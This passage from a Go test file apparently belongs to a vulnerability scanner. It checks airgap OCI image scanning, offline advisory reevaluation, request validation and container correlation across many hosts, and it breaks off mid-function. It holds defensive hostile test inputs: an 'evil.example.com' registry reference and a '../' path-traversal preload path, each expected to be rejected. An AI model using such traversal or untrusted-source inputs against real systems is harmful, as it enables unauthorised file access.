		t.Fatalf("airgap reevaluate hit status = %d: %s", rr.Code, rr.Body.String())
	}
	reevalMissBody, err := json.Marshal(OCIScanRequest{
		ImageRef:         apiTestOCIRegistry + "/" + apiTestOCIRepository + "@sha256:" + strings.Repeat("e", 64),
		Platform:         "linux/amd64",
		ReevaluateCached: true,
	})
	if err != nil {
		t.Fatalf("marshal reeval miss: %v", err)
	}
	rr = postOCIScan(t, s, p, reevalMissBody)
	if rr.Code != http.StatusNotFound {
		t.Fatalf("airgap reevaluate miss status = %d, want 404: %s", rr.Code, rr.Body.String())
	}
	plainBody, err := json.Marshal(OCIScanRequest{ImageRef: apiTestOCIRegistry + "/" + apiTestOCIRepository + ":15.3.3"})
	if err != nil {
		t.Fatalf("marshal plain airgap request: %v", err)
	}
	rr = postOCIScan(t, s, p, plainBody)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("plain airgap image_ref status = %d, want 422: %s", rr.Code, rr.Body.String())
	}
	if extractor.pullCount() != 0 {
		t.Fatalf("airgap hub pulled %d time(s)", extractor.pullCount())
	}
	if osvMock.callCount() != 0 {
		t.Fatalf("airgap hub called OSV %d time(s)", osvMock.callCount())
	}
}

func TestOCIScanReevaluateCachedChangedAdvisoryAndValidation(t *testing.T) {
	t.Parallel()
	layoutDir, _ := apiTestOCINextLayout(t)
	extractor := &apiTestOCIExtractor{}
	hub := apiTestNewHub(t, extractor, false)
	key := apiTestPreloadNext(t, hub, layoutDir)
	priv := newScanSigningKey(t)
	signedAt := time.Date(2026, 11, 1, 12, 0, 0, 0, time.UTC)
	bundlePath := filepath.Join(t.TempDir(), "bundle.json")
	writeScanSignedBundle(t, priv, bundlePath, []byte(apiTestOCIBundleV1), signedAt)
	osvMock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:               analyzer.New(nil),
		Triage:                 offlineTriage(),
		AirgapMode:             true,
		OCIHubScanner:          hub,
		OCIOnlineOSVQuerier:    osvMock,
		OfflineBundlePath:      bundlePath,
		OfflineBundlePubKey:    &priv.PublicKey,
		OfflineBundleMaxAge:    time.Hour,
		Now:                    func() time.Time { return signedAt.Add(10 * time.Minute) },
		DisableOutboxWorkers:   true,
		DisableAnalysisWorkers: true,
	})
	if _, err := s.reloadOfflineBundleIfChanged(); err != nil {
		t.Fatalf("load signed bundle V1: %v", err)
	}
	p := k8sOCIAdminPrincipal()
	imageRef := apiTestOCIRegistry + "/" + apiTestOCIRepository + "@" + key.ManifestDigest
	reevalBody, err := json.Marshal(OCIScanRequest{ImageRef: imageRef, Platform: "linux/amd64", ReevaluateCached: true})
	if err != nil {
		t.Fatalf("marshal reevaluate request: %v", err)
	}
	rr := postOCIScan(t, s, p, reevalBody)
	if rr.Code != http.StatusOK {
		t.Fatalf("reevaluate V1 status = %d: %s", rr.Code, rr.Body.String())
	}
	var v1 oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &v1); err != nil {
		t.Fatalf("decode V1 report: %v", err)
	}
	if len(v1.Vulnerabilities) != 0 || !v1.CacheHit || !v1.AdvisoryReevaluated || !v1.DigestVerified || v1.FindingOrigin != oci.FindingOriginOCIImage || len(v1.Limitations) != 2 {
		t.Fatalf("unexpected V1 report: %+v", v1)
	}

	writeScanSignedBundle(t, priv, bundlePath, []byte(apiTestOCIBundleV2), signedAt)
	if _, err := s.reloadOfflineBundleIfChanged(); err != nil {
		t.Fatalf("reload signed bundle V2: %v", err)
	}
	rr = postOCIScan(t, s, p, reevalBody)
	if rr.Code != http.StatusOK {
		t.Fatalf("reevaluate V2 status = %d: %s", rr.Code, rr.Body.String())
	}
	var v2 oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &v2); err != nil {
		t.Fatalf("decode V2 report: %v", err)
	}
	if len(v2.Vulnerabilities) != 1 {
		t.Fatalf("V2 vulnerabilities = %+v", v2.Vulnerabilities)
	}
	vuln := v2.Vulnerabilities[0]
	if vuln.VulnID != "CVE-2025-55182" || vuln.FindingOrigin != oci.FindingOriginOCIImage || vuln.Package != "next" || vuln.Version != "15.3.3" {
		t.Fatalf("unexpected V2 vulnerability: %+v", vuln)
	}
	if !v2.CacheHit || !v2.AdvisoryReevaluated || !v2.DigestVerified {
		t.Fatalf("V2 flags: %+v", v2)
	}
	if extractor.pullCount() != 0 {
		t.Fatalf("changed advisory reevaluation pulled %d time(s)", extractor.pullCount())
	}
	if osvMock.callCount() != 0 {
		t.Fatalf("changed advisory reevaluation called OSV %d time(s)", osvMock.callCount())
	}

	cases := []struct {
		name string
		req  OCIScanRequest
		want int
	}{
		{
			name: "cache miss",
			req:  OCIScanRequest{ImageRef: apiTestOCIRegistry + "/" + apiTestOCIRepository + "@sha256:" + strings.Repeat("d", 64), Platform: "linux/amd64", ReevaluateCached: true},
			want: http.StatusNotFound,
		},
		{
			name: "unapproved registry",
			req:  OCIScanRequest{ImageRef: "evil.example.com/org/next@" + key.ManifestDigest, Platform: "linux/amd64", ReevaluateCached: true},
			want: http.StatusForbidden,
		},
		{
			name: "missing repository",
			req:  OCIScanRequest{Registry: apiTestOCIRegistry, ImageDigest: key.ManifestDigest, Platform: "linux/amd64", ReevaluateCached: true},
			want: http.StatusBadRequest,
		},
		{
			name: "missing digest",
			req:  OCIScanRequest{Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, Platform: "linux/amd64", ReevaluateCached: true},
			want: http.StatusBadRequest,
		},
		{
			name: "tag only",
			req:  OCIScanRequest{ImageRef: apiTestOCIRegistry + "/" + apiTestOCIRepository + ":15.3.3", Platform: "linux/amd64", ReevaluateCached: true},
			want: http.StatusBadRequest,
		},
		{
			name: "missing platform",
			req:  OCIScanRequest{Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest, ReevaluateCached: true},
			want: http.StatusBadRequest,
		},
		{
			name: "non canonical platform",
			req:  OCIScanRequest{Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest, Platform: "Linux/AMD64", ReevaluateCached: true},
			want: http.StatusBadRequest,
		},
		{
			name: "packages combination",
			req: OCIScanRequest{
				Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
				Platform: "linux/amd64", ReevaluateCached: true,
				Packages: []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}},
			},
			want: http.StatusBadRequest,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			body, err := json.Marshal(tc.req)
			if err != nil {
				t.Fatalf("marshal request: %v", err)
			}
			rr := postOCIScan(t, s, p, body)
			if rr.Code != tc.want {
				t.Fatalf("status = %d, want %d: %s", rr.Code, tc.want, rr.Body.String())
			}
		})
	}
	if extractor.pullCount() != 0 || osvMock.callCount() != 0 {
		t.Fatalf("validation requests triggered pulls=%d osv=%d", extractor.pullCount(), osvMock.callCount())
	}
}

func TestOCIScanHubDisabledAndCorrelation(t *testing.T) {
	t.Parallel()
	t.Run("hub disabled", func(t *testing.T) {
		s, _ := newScanHandlerServerWithOptions(t, Options{Analyzer: analyzer.New(nil), Triage: offlineTriage(), DisableOSVNetwork: true})
		p := k8sOCIAdminPrincipal()
		for _, req := range []OCIScanRequest{
			{Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: "sha256:" + strings.Repeat("a", 64), Platform: "linux/amd64", ReevaluateCached: true},
			{Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: "sha256:" + strings.Repeat("a", 64), Platform: "linux/amd64", UseDigestCache: true},
		} {
			body, err := json.Marshal(req)
			if err != nil {
				t.Fatalf("marshal request: %v", err)
			}
			rr := postOCIScan(t, s, p, body)
			if rr.Code != http.StatusUnprocessableEntity || !strings.Contains(rr.Body.String(), "hub digest-keyed OCI scanning is not enabled") {
				t.Fatalf("hub disabled status = %d body=%s", rr.Code, rr.Body.String())
			}
		}
	})

	t.Run("container correlation", func(t *testing.T) {
		layoutDir, _ := apiTestOCINextLayout(t)
		extractor := &apiTestOCIExtractor{}
		hub := apiTestNewHub(t, extractor, false)
		key := apiTestPreloadNext(t, hub, layoutDir)
		s, st := newScanHandlerServerWithOptions(t, Options{
			Analyzer:      analyzer.New(nil),
			Triage:        offlineTriage(),
			AirgapMode:    true,
			OCIHubScanner: hub,
		})
		baseReq := OCIScanRequest{
			Registry:       apiTestOCIRegistry,
			Repository:     apiTestOCIRepository,
			ImageDigest:    key.ManifestDigest,
			Platform:       "linux/amd64",
			UseDigestCache: true,
		}
		explicit := baseReq
		explicit.CorrelateContainers = []oci.RunningContainerTarget{{
			HostID: "h1", Hostname: "edge-1", ContainerID: "c1", ContainerName: "web",
			State: "running", Image: "example.local/test:1.0", ImageDigest: key.ManifestDigest, Platform: "linux/amd64",
		}}
		body, err := json.Marshal(explicit)
		if err != nil {
			t.Fatalf("marshal explicit correlation: %v", err)
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), body)
		if rr.Code != http.StatusOK {
			t.Fatalf("explicit correlation status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode explicit correlation: %v", err)
		}
		if report.CorrelationStatus != oci.CorrelationStatusCorrelated || report.CorrelationReason != "verified_manifest_digest_and_platform_match" {
			t.Fatalf("explicit correlation status = %q / %q", report.CorrelationStatus, report.CorrelationReason)
		}
		if len(report.CorrelatedContainers) != 1 || report.CorrelatedContainers[0].ContainerID != "c1" ||
			report.CorrelatedContainers[0].PlatformSource != "container_explicit" ||
			report.CorrelatedContainers[0].MatchedDigest != key.ManifestDigest {
			t.Fatalf("explicit correlated containers = %+v", report.CorrelatedContainers)
		}

		ctx := context.Background()
		now := time.Now().UTC()
		host := models.Host{
			ID: "hst_corr", WorkspaceID: models.DefaultWorkspaceID, Hostname: "corr-host",
			OS: "linux", Arch: "amd64", Status: models.HostStatusOnline,
			CreatedAt: now, LastHeartbeatAt: now,
		}
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("upsert host: %v", err)
		}
		snap := models.Snapshot{
			ID: "snap_corr", WorkspaceID: models.DefaultWorkspaceID, HostID: host.ID,
			CollectedAt: now, CreatedAt: now,
			Facts: models.SnapshotFacts{
				Host: models.HostMetadata{Hostname: "corr-host", OS: "linux", Arch: "amd64"},
				Docker: models.DockerPosture{
					Available: true,
					Containers: []models.DockerContainer{{
						ID: "wc1", Name: "web", Image: "example.local/test:1.0",
						ImageDigest: key.ManifestDigest, State: "running",
					}},
				},
			},
		}
		if err := st.CreateSnapshot(ctx, snap); err != nil {
			t.Fatalf("create snapshot: %v", err)
		}

		workspaceReq := baseReq
		workspaceReq.CorrelateWorkspaceContainers = true
		werkBody, err := json.Marshal(workspaceReq)
		if err != nil {
			t.Fatalf("marshal workspace correlation: %v", err)
		}
		rr = postOCIScan(t, s, k8sOCIAdminPrincipal(), werkBody)
		if rr.Code != http.StatusForbidden {
			t.Fatalf("workspace correlation without hosts:read status = %d, want 403: %s", rr.Code, rr.Body.String())
		}
		hostsPrincipal := &auth.Principal{
			Kind:        auth.PrincipalAPIKey,
			ID:          "key_hosts",
			WorkspaceID: models.DefaultWorkspaceID,
			Permissions: []string{models.PermScansEvaluate, models.PermHostsRead},
		}
		hostsPrincipal.IndexPermissions()
		rr = postOCIScan(t, s, hostsPrincipal, werkBody)
		if rr.Code != http.StatusOK {
			t.Fatalf("workspace correlation status = %d: %s", rr.Code, rr.Body.String())
		}
		report = oci.ScanReport{}
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode workspace correlation: %v", err)
		}
		if report.CorrelationStatus != oci.CorrelationStatusCorrelated || len(report.CorrelatedContainers) != 1 {
			t.Fatalf("workspace correlation = %q / %+v", report.CorrelationStatus, report.CorrelatedContainers)
		}
		correlated := report.CorrelatedContainers[0]
		if correlated.HostID != "hst_corr" || correlated.ContainerID != "wc1" || correlated.PlatformSource != "host_inferred" || correlated.Platform != "linux/amd64" {
			t.Fatalf("workspace correlated container = %+v", correlated)
		}
	})
}

func TestOCIHubScannerEnvOptInConfig(t *testing.T) {
	layoutDir, image := apiTestOCINextLayout(t)
	manifestPath := filepath.Join(t.TempDir(), "preload.json")
	manifestBytes, err := json.Marshal([]map[string]any{{
		"workspace_id": models.DefaultWorkspaceID,
		"registry":     apiTestOCIRegistry,
		"repository":   apiTestOCIRepository,
		"path":         layoutDir,
		"platform":     "linux/amd64",
	}})
	if err != nil {
		t.Fatalf("marshal preload manifest: %v", err)
	}
	if err := os.WriteFile(manifestPath, manifestBytes, 0644); err != nil {
		t.Fatalf("write preload manifest: %v", err)
	}
	t.Setenv("VULNFROG_OCI_DIGEST_SCAN_ENABLED", "true")
	t.Setenv("VULNFROG_OCI_ALLOWED_REGISTRIES", apiTestOCIRegistry)
	t.Setenv("VULNFROG_OCI_ALLOWED_REPOSITORIES", models.DefaultWorkspaceID+"="+apiTestOCIRegistry+"/"+apiTestOCIRepository)
	t.Setenv("VULNFROG_OCI_PRELOAD_MANIFEST", manifestPath)
	t.Setenv("VULNFROG_OCI_DOCKER_CONFIG", "")
	t.Setenv("VULNFROG_OCI_CACHE_MAX_ENTRIES", "999999")
	t.Setenv("VULNFROG_OCI_CACHE_TTL", "999h")
	t.Setenv("VULNFROG_OCI_MAX_CONCURRENT_PULLS", "999")
	osvMock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:             analyzer.New(nil),
		Triage:               offlineTriage(),
		AirgapMode:           true,
		OCIOnlineOSVQuerier:  osvMock,
		DisableOutboxWorkers: true,
	})
	if s.ociHubScanner == nil || !s.ociHubScanner.AirgapMode() {
		t.Fatalf("env opt-in did not initialize airgap hub: %v", s.ociHubScanner != nil)
	}
	if stats := s.ociHubScanner.CacheStats(); stats.Entries != 1 {
		t.Fatalf("env preload cache entries = %d, want 1", stats.Entries)
	}
	p := k8sOCIAdminPrincipal()
	hitBody, err := json.Marshal(OCIScanRequest{
		Registry:       apiTestOCIRegistry,
		Repository:     apiTestOCIRepository,
		ImageDigest:    image.manifestDigest,
		Platform:       "linux/amd64",
		UseDigestCache: true,
	})
	if err != nil {
		t.Fatalf("marshal hit: %v", err)
	}
	rr := postOCIScan(t, s, p, hitBody)
	if rr.Code != http.StatusOK {
		t.Fatalf("env hub hit status = %d: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode env hub report: %v", err)
	}
	if !report.CacheHit || !report.AdvisoryReevaluated || report.Image.Digest != image.manifestDigest {
		t.Fatalf("env hub report = %+v", report)
	}
	if osvMock.callCount() != 0 {
		t.Fatalf("env airgap hub called OSV %d time(s)", osvMock.callCount())
	}
}

func TestOCIHubScannerEnvPreloadRejectsDockerSaveAndTraversal(t *testing.T) {
	dockerPath := filepath.Join(t.TempDir(), "docker.tar")
	dockerTar := apiTestOCIBuildTar(t, []apiTestOCITarEntry{
		{name: "manifest.json", body: []byte(`[{"Config":"config.json","RepoTags":["repo:1"],"Layers":["layer.tar"]}]`)},
		{name: "config.json", body: []byte(`{"architecture":"amd64","os":"linux"}`)},
		{name: "layer.tar", body: apiTestOCIBuildTar(t, []apiTestOCITarEntry{{name: "etc/os-release", body: []byte("ID=debian\nVERSION_ID=12\n")}})},
	})
	if err := os.WriteFile(dockerPath, dockerTar, 0644); err != nil {
		t.Fatalf("write docker save archive: %v", err)
	}
	root := t.TempDir()
	layoutDir := filepath.Join(root, "valid-layout")
	layer := apiTestOCIBuildTar(t, []apiTestOCITarEntry{{name: "etc/os-release", body: []byte("ID=debian\nVERSION_ID=12\n")}})
	apiTestOCIWriteLayout(t, layoutDir, apiTestOCIBuildImage(t, [][]byte{layer}))
	subDir := filepath.Join(root, "sub")
	if err := os.MkdirAll(subDir, 0755); err != nil {
		t.Fatalf("mkdir subdir: %v", err)
	}
	traversalPath := subDir + "/../valid-layout"
	if info, err := os.Stat(traversalPath); err != nil || !info.IsDir() {
		t.Fatalf("traversal path does not resolve to valid layout: %v", err)
	}
	manifestPath := filepath.Join(root, "preload.json")
	manifestBytes, err := json.Marshal([]map[string]any{
		{"workspace_id": models.DefaultWorkspaceID, "registry": apiTestOCIRegistry, "repository": apiTestOCIRepository, "path": dockerPath, "platform": "linux/amd64"},
		{"workspace_id": models.DefaultWorkspaceID, "registry": apiTestOCIRegistry, "repository": apiTestOCIRepository, "path": traversalPath, "platform": "linux/amd64"},
	})
	if err != nil {
		t.Fatalf("marshal preload manifest: %v", err)
	}
	if err := os.WriteFile(manifestPath, manifestBytes, 0644); err != nil {
		t.Fatalf("write preload manifest: %v", err)
	}
	t.Setenv("VULNFROG_OCI_DIGEST_SCAN_ENABLED", "true")
	t.Setenv("VULNFROG_OCI_ALLOWED_REGISTRIES", apiTestOCIRegistry)
	t.Setenv("VULNFROG_OCI_ALLOWED_REPOSITORIES", models.DefaultWorkspaceID+"="+apiTestOCIRegistry+"/"+apiTestOCIRepository)
	t.Setenv("VULNFROG_OCI_PRELOAD_MANIFEST", manifestPath)
	t.Setenv("VULNFROG_OCI_DOCKER_CONFIG", "")
	hub := initOCIHubScannerFromEnv(true, 0, time.Now)
	if hub == nil {
		t.Fatal("env opt-in did not initialize hub")
	}
	if stats := hub.CacheStats(); stats.Entries != 0 {
		t.Fatalf("rejected preload entries cached %d entries", stats.Entries)
	}
	cleanManifestPath := filepath.Join(root, "preload-clean.json")
	cleanManifestBytes, err := json.Marshal([]map[string]any{
		{"workspace_id": models.DefaultWorkspaceID, "registry": apiTestOCIRegistry, "repository": apiTestOCIRepository, "path": layoutDir, "platform": "linux/amd64"},
	})
	if err != nil {
		t.Fatalf("marshal clean preload manifest: %v", err)
	}
	if err := os.WriteFile(cleanManifestPath, cleanManifestBytes, 0644); err != nil {
		t.Fatalf("write clean preload manifest: %v", err)
	}
	t.Setenv("VULNFROG_OCI_PRELOAD_MANIFEST", cleanManifestPath)
	hub = initOCIHubScannerFromEnv(true, 0, time.Now)
	if hub == nil {
		t.Fatal("env opt-in did not initialize hub for clean path")
	}
	if stats := hub.CacheStats(); stats.Entries != 1 {
		t.Fatalf("clean preload path cached %d entries, want 1", stats.Entries)
	}
}

func TestOCIScanAirgapMixedInputPrecedence(t *testing.T) {
	t.Parallel()
	p := k8sOCIAdminPrincipal()
	airgapServer, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:   analyzer.New(nil),
		Triage:     offlineTriage(),
		AirgapMode: true,
	})
	onlineServer, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:          analyzer.New(nil),
		Triage:            offlineTriage(),
		DisableOSVNetwork: true,
	})
	imageRef := apiTestOCIRegistry + "/" + apiTestOCIRepository + "@sha256:" + strings.Repeat("a", 64)
	packages := []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}}
	cases := []struct {
		name             string
		useDigestCache   bool
		reevaluateCached bool
	}{
		{name: "use_digest_cache", useDigestCache: true},
		{name: "reevaluate_cached", reevaluateCached: true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			body, err := json.Marshal(OCIScanRequest{
				ImageRef:         imageRef,
				Packages:         packages,
				Platform:         "linux/amd64",
				UseDigestCache:   tc.useDigestCache,
				ReevaluateCached: tc.reevaluateCached,
			})
			if err != nil {
				t.Fatalf("marshal mixed request: %v", err)
			}
			rr := postOCIScan(t, airgapServer, p, body)
			if rr.Code != http.StatusUnprocessableEntity || !strings.Contains(rr.Body.String(), "remote image pulls are disabled in airgap mode") {
				t.Fatalf("airgap mixed status = %d body=%s", rr.Code, rr.Body.String())
			}
			rr = postOCIScan(t, onlineServer, p, body)
			if rr.Code != http.StatusBadRequest || !strings.Contains(rr.Body.String(), "image_ref and packages cannot be combined") {
				t.Fatalf("online mixed status = %d body=%s", rr.Code, rr.Body.String())
			}
		})
	}
}

type apiTestOCIPagedHostsStore struct {
	store.Store
	hosts     []models.Host
	snapshots map[string]*models.Snapshot
	pageCalls int
}

func (s *apiTestOCIPagedHostsStore) ListHostsPage(ctx context.Context, workspaceID, afterHostID string, limit int) ([]models.Host, error) {
	s.pageCalls++
	if limit <= 0 {
		limit = 50
	}
	out := make([]models.Host, 0, limit)
	for _, host := range s.hosts {
		if host.WorkspaceID != workspaceID || host.ID <= afterHostID {
			continue
		}
		out = append(out, host)
		if len(out) >= limit {
			break
		}
	}
	return out, nil
}

func (s *apiTestOCIPagedHostsStore) GetLatestSnapshots(ctx context.Context, workspaceID string, hostIDs []string) (map[string]*models.Snapshot, error) {
	out := make(map[string]*models.Snapshot, len(hostIDs))
	for _, id := range hostIDs {
		if snap := s.snapshots[id]; snap != nil && snap.WorkspaceID == workspaceID {
			out[id] = snap
		}
	}
	return out, nil
}

func newOCICorrelationTestHub(t *testing.T) (*oci.HubScanner, oci.DigestCacheKey) {
	t.Helper()
	layoutDir, _ := apiTestOCINextLayout(t)
	extractor := &apiTestOCIExtractor{}
	hub := apiTestNewHub(t, extractor, false)
	key := apiTestPreloadNext(t, hub, layoutDir)
	return hub, key
}

func newOCICorrelationTestServer(t *testing.T, hub *oci.HubScanner, hosts []models.Host, snapshots map[string]*models.Snapshot) (*Server, *apiTestOCIPagedHostsStore) {
	t.Helper()
	rawBundle, err := json.Marshal(map[string]any{
		"advisories": []map[string]any{{
			"id":       "CVE-2099-0001",
			"summary":  "offline npm placeholder",
			"severity": "low",
			"affected_packages": []map[string]any{{
				"name":      "unused-pkg",
				"ecosystem": "npm",
				"versions":  []string{"0.0.1"},
				"fixed":     "9.9.9",
			}},
		}},
		"kev_cves": map[string]string{},
	})
	if err != nil {
		t.Fatalf("marshal correlation test bundle: %v", err)
	}
	bundle, err := analyzer.ParseOfflineBundle(rawBundle)
	if err != nil {
		t.Fatalf("parse correlation test bundle: %v", err)
	}
	triage := offlineTriage()
	triage.SetOfflineBundle(bundle)
	s, st := newScanHandlerServerWithOptions(t, Options{
		Analyzer:              analyzer.New(nil),
		Triage:                triage,
		AirgapMode:            true,
		OfflineBundleSHA256:   "sha256:" + strings.Repeat("f", 64),
		OfflineBundleVerified: true,
		OCIHubScanner:         hub,
	})
	fake := &apiTestOCIPagedHostsStore{Store: st, hosts: hosts, snapshots: snapshots}
	s.store = fake
	return s, fake
}

func TestOCIScanWorkspaceCorrelationScansPastPreviousLimits(t *testing.T) {
	t.Parallel()
	now := time.Now().UTC()
	nonMatchDigest := "sha256:" + strings.Repeat("b", 64)
	hosts := make([]models.Host, 521)
	snapshots := make(map[string]*models.Snapshot, len(hosts))
	hostID := func(i int) string { return fmt.Sprintf("hst_%04d", i) }
	for i := range hosts {
		id := hostID(i)
		hosts[i] = models.Host{
			ID: id, WorkspaceID: models.DefaultWorkspaceID, Hostname: id,
			OS: "linux", Arch: "amd64", Status: models.HostStatusOnline,
			CreatedAt: now, LastHeartbeatAt: now,
		}
	}
	hub, key := newOCICorrelationTestHub(t)
	// The matching container is beyond 500 hosts and 1000 non-matching candidates.
	for i := 0; i < 520; i++ {
		id := hostID(i)
		snapshots[id] = &models.Snapshot{
			ID: "snap_" + id, WorkspaceID: models.DefaultWorkspaceID, HostID: id, CollectedAt: now, CreatedAt: now,
			Facts: models.SnapshotFacts{
				Host: models.HostMetadata{Hostname: id, OS: "linux", Arch: "amd64"},
				Docker: models.DockerPosture{Available: true, Containers: []models.DockerContainer{
					{ID: "c_" + id + "_a", Name: "a", Image: "example.local/test:1.0", ImageDigest: nonMatchDigest, State: "running"},
					{ID: "c_" + id + "_b", Name: "b", Image: "example.local/test:1.0", ImageDigest: nonMatchDigest, State: "running"},
				}},
			},
		}
	}
	matchHostID := hostID(520)
	snapshots[matchHostID] = &models.Snapshot{
		ID: "snap_" + matchHostID, WorkspaceID: models.DefaultWorkspaceID, HostID: matchHostID, CollectedAt: now, CreatedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: matchHostID, OS: "linux", Arch: "amd64"},
			Docker: models.DockerPosture{Available: true, Containers: []models.DockerContainer{
				{ID: "c_match", Name: "match", Image: "example.local/test:1.0", ImageDigest: key.ManifestDigest, State: "running"},
			}},
		},
	}
	s, fake := newOCICorrelationTestServer(t, hub, hosts, snapshots)
	body, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true, CorrelateWorkspaceContainers: true,
	})
	if err != nil {
		t.Fatalf("marshal workspace correlation request: %v", err)
	}
	hostsPrincipal := &auth.Principal{
		Kind: auth.PrincipalAPIKey, ID: "key_hosts", WorkspaceID: models.DefaultWorkspaceID,
		Permissions: []string{models.PermScansEvaluate, models.PermHostsRead},
	}
	hostsPrincipal.IndexPermissions()
	rr := postOCIScan(t, s, hostsPrincipal, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("workspace correlation status = %d: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode workspace correlation report: %v", err)
	}
	if report.CorrelationStatus != oci.CorrelationStatusCorrelated || len(report.CorrelatedContainers) != 1 {
		t.Fatalf("workspace correlation = %q / %+v / warnings=%v", report.CorrelationStatus, report.CorrelatedContainers, report.Warnings)
	}
	if matched := report.CorrelatedContainers[0]; matched.HostID != matchHostID || matched.ContainerID != "c_match" {
		t.Fatalf("workspace correlated container = %+v", matched)
	}
	if fake.pageCalls < 6 {
		t.Fatalf("workspace correlation host page calls = %d, want at least 6", fake.pageCalls)
	}
	for _, warning := range report.Warnings {
		if warning == ociWorkspaceCorrelationWarning {
			t.Fatalf("unexpected truncation warning: %v", report.Warnings)
		}
	}
}

func TestOCIScanWorkspaceCorrelationMarksTruncatedScanIncomplete(t *testing.T) {
	t.Parallel()
	now := time.Now().UTC()
	hosts := make([]models.Host, maxOCIWorkspaceHosts+1)
	for i := range hosts {
		id := fmt.Sprintf("hst_%05d", i)
		hosts[i] = models.Host{
			ID: id, WorkspaceID: models.DefaultWorkspaceID, Hostname: id,
			OS: "linux", Arch: "amd64", Status: models.HostStatusOnline,
			CreatedAt: now, LastHeartbeatAt: now,
		}
	}
	hub, key := newOCICorrelationTestHub(t)
	s, _ := newOCICorrelationTestServer(t, hub, hosts, nil)
	body, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true, CorrelateWorkspaceContainers: true,
	})
	if err != nil {
		t.Fatalf("marshal truncated workspace correlation request: %v", err)
	}
	hostsPrincipal := &auth.Principal{
		Kind: auth.PrincipalAPIKey, ID: "key_hosts", WorkspaceID: models.DefaultWorkspaceID,
		Permissions: []string{models.PermScansEvaluate, models.PermHostsRead},
	}
	hostsPrincipal.IndexPermissions()
	rr := postOCIScan(t, s, hostsPrincipal, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("truncated workspace correlation status = %d: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode truncated workspace correlation report: %v", err)
	}
	if report.Complete || !report.Partial {
		t.Fatalf("truncated report complete=%v partial=%v", report.Complete, report.Partial)
	}
	foundWarning := false
	for _, warning := range report.Warnings {
		if warning == ociWorkspaceCorrelationWarning {
			foundWarning = true
			break
		}
	}
	if !foundWarning {
		t.Fatalf("truncated report warnings = %v", report.Warnings)
	}
}

func TestOCIScanCombinedCorrelationPreservesWorkspaceMatchAndMarksOverCapIncomplete(t *testing.T) {
	t.Parallel()
	now := time.Now().UTC()
	hub, key := newOCICorrelationTestHub(t)
	matchHost := models.Host{
		ID: "hst_ws_match", WorkspaceID: models.DefaultWorkspaceID, Hostname: "ws-match",
		OS: "linux", Arch: "amd64", Status: models.HostStatusOnline,
		CreatedAt: now, LastHeartbeatAt: now,
	}
	wsSnaps := map[string]*models.Snapshot{
		matchHost.ID: {
			ID: "snap_ws_match", WorkspaceID: models.DefaultWorkspaceID, HostID: matchHost.ID,
			CollectedAt: now, CreatedAt: now,
			Facts: models.SnapshotFacts{
				Host: models.HostMetadata{Hostname: "ws-match", OS: "linux", Arch: "amd64"},
				Docker: models.DockerPosture{
					Available: true,
					Containers: []models.DockerContainer{{
						ID: "c_ws_sole", Name: "ws-app", State: "running",
						Image:       apiTestOCIRegistry + "/" + apiTestOCIRepository + ":1.0",
						ImageDigest: apiTestOCIRegistry + "/" + apiTestOCIRepository + "@" + key.ManifestDigest,
					}},
				},
			},
		},
	}
	s, _ := newOCICorrelationTestServer(t, hub, []models.Host{matchHost}, wsSnaps)
	hostsPrincipal := &auth.Principal{
		Kind: auth.PrincipalAPIKey, ID: "key_hosts", WorkspaceID: models.DefaultWorkspaceID,
		Permissions: []string{models.PermScansEvaluate, models.PermHostsRead},
	}
	hostsPrincipal.IndexPermissions()

	nonMatches := make([]oci.RunningContainerTarget, maxOCICorrelateContainers)
	for i := range nonMatches {
		nonMatches[i] = oci.RunningContainerTarget{
			HostID: fmt.Sprintf("ext_%04d", i), ContainerID: fmt.Sprintf("c_ext_%04d", i),
			State: "running", ImageDigest: "sha256:" + strings.Repeat("e", 64), Platform: "linux/amd64",
		}
	}
	body, err := json.Marshal(OCIScanRequest{
		Registry: apiTestOCIRegistry, Repository: apiTestOCIRepository, ImageDigest: key.ManifestDigest,
		Platform: "linux/amd64", UseDigestCache: true,
		CorrelateContainers: nonMatches, CorrelateWorkspaceContainers: true,
	})
